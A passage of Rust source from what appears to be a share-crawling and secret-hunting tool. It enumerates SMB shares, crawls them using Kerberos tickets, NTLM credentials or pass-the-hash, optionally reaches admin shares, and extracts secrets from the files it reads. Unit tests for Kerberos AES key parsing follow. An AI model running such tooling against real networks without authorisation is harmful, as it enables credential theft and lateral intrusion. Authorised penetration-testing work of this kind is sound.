                        checkpoint.record(&c.name, &s);
                        s
                    }
                    // A failed host is intentionally not recorded, so a resume retries it.
                    Err(e) => {
                        warn!("{}: {}", c.name, e);
                        Vec::new()
                    }
                }
            })
            .collect()
    });
    info!("enumerated {} share(s)", shares.len());

    // 3b/3c. Crawl readable shares for files / interesting files, then extract secrets. On the
    // pure-Rust path, both happen per host so the crawl checkpoint can persist each host's results.
    let (files, secrets): (Vec<FileEntry>, Vec<SecretFinding>) = if cli.no_crawl {
        (Vec::new(), Vec::new())
    } else {
        let mut ccfg = crawl::CrawlConfig {
            max_depth: cli.max_depth,
            max_files_per_share: cli.max_files,
            ..Default::default()
        };
        if cli.crawl_admin {
            ccfg = ccfg.with_admin_shares();
        }
        let matcher = build_matcher(cli);

        let (files, secrets): (Vec<FileEntry>, Vec<SecretFinding>) = if kerb.is_some()
            || pure_crawl_cred.is_some()
        {
            // Pure-Rust session (Kerberos ticket, or NTLM credential / pass-the-hash): walk and
            // read each host's shares over the authenticated SMB session (as the remote identity),
            // reading secret-candidate files in-session, then extract secrets from that host's bytes
            // immediately so they can be checkpointed.
            use std::collections::BTreeMap;
            let mut by_host: BTreeMap<&str, Vec<String>> = BTreeMap::new();
            for s in &shares {
                by_host
                    .entry(s.computer.as_str())
                    .or_default()
                    .push(s.name.clone());
            }
            let groups: Vec<(String, Vec<String>)> = by_host
                .into_iter()
                .map(|(h, n)| (h.to_string(), n))
                .collect();
            let per_host: Vec<(Vec<FileEntry>, Vec<SecretFinding>)> = pool.install(|| {
                groups
                    .par_iter()
                    .map(|(host, names)| {
                        // Crawled in a previous run: reuse stored files + secrets, no connect.
                        if let Some(cached) = crawl_ckpt.cached(host) {
                            return cached;
                        }
                        limiter.acquire();
                        let crawled = if let Some(ka) = &kerb {
                            smb::pure::crawl_host_files_kerberos(host, ka, names, &ccfg, &matcher)
                        } else {
                            let cred = pure_crawl_cred.as_ref().expect("pure crawl credential");
                            smb::pure::crawl_host_files(host, cred, names, &ccfg, &matcher)
                        };
                        match crawled {
                            Ok(f) => {
                                let s = scan_for_secrets(cli, pool, &f);
                                crawl_ckpt.record(host, &f, &s);
                                (f, s)
                            }
                            // A failed host is not recorded, so a resume retries it.
                            Err(e) => {
                                warn!("{host}: crawl: {e}");
                                (Vec::new(), Vec::new())
                            }
                        }
                    })
                    .collect()
            });
            let mut files = Vec::new();
            let mut secrets = Vec::new();
            for (f, s) in per_host {
                files.extend(f);
                secrets.extend(s);
            }
            (files, secrets)
        } else {
            // Caller-context backends (Windows-native / libsmbclient): crawl via the OS UNC layer,
            // then extract secrets by reading from the UNC path on demand (no crawl checkpoint —
            // the live filesystem is re-read on resume, unlike the pure path's in-session bytes).
            let files: Vec<FileEntry> = pool.install(|| {
                shares
                    .par_iter()
                    .flat_map(|s| crawl::crawl_share(&s.computer, &s.name, &ccfg, &matcher))
                    .collect()
            });
            let secrets = scan_for_secrets(cli, pool, &files);
            (files, secrets)
        };
        let n_interesting = files.iter().filter(|f| f.interesting).count();
        info!(
            "crawled {} file(s)/folder(s), {} interesting",
            files.len(),
            n_interesting
        );
        (files, secrets)
    };

    Ok((computers, shares, files, secrets))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parse_aes_key_accepts_aes128_and_aes256() {
        let k128 = parse_aes_key(&"ab".repeat(16)).unwrap();
        assert_eq!(k128.etype, sm_krb::Etype::Aes128CtsHmacSha1_96);
        assert_eq!(k128.bytes.len(), 16);

        // Whitespace (e.g. pasted in groups) is ignored; 64 hex → AES256.
        let k256 = parse_aes_key(
            "00112233 44556677 8899aabb ccddeeff 00112233 44556677 8899aabb ccddeeff",
        )
        .unwrap();
        assert_eq!(k256.etype, sm_krb::Etype::Aes256CtsHmacSha1_96);
        assert_eq!(k256.bytes.len(), 32);
        assert_eq!(k256.bytes[0], 0x00);
        assert_eq!(k256.bytes[31], 0xff);
    }

    #[test]
    fn parse_aes_key_rejects_bad_input() {
        // Wrong length (not 16 or 32 bytes).
        assert!(parse_aes_key(&"aa".repeat(20)).is_err());
        // Odd number of hex digits.
        assert!(parse_aes_key("abc").is_err());
        // Non-hex characters.
        assert!(parse_aes_key(&"zz".repeat(32)).is_err());
    }
}
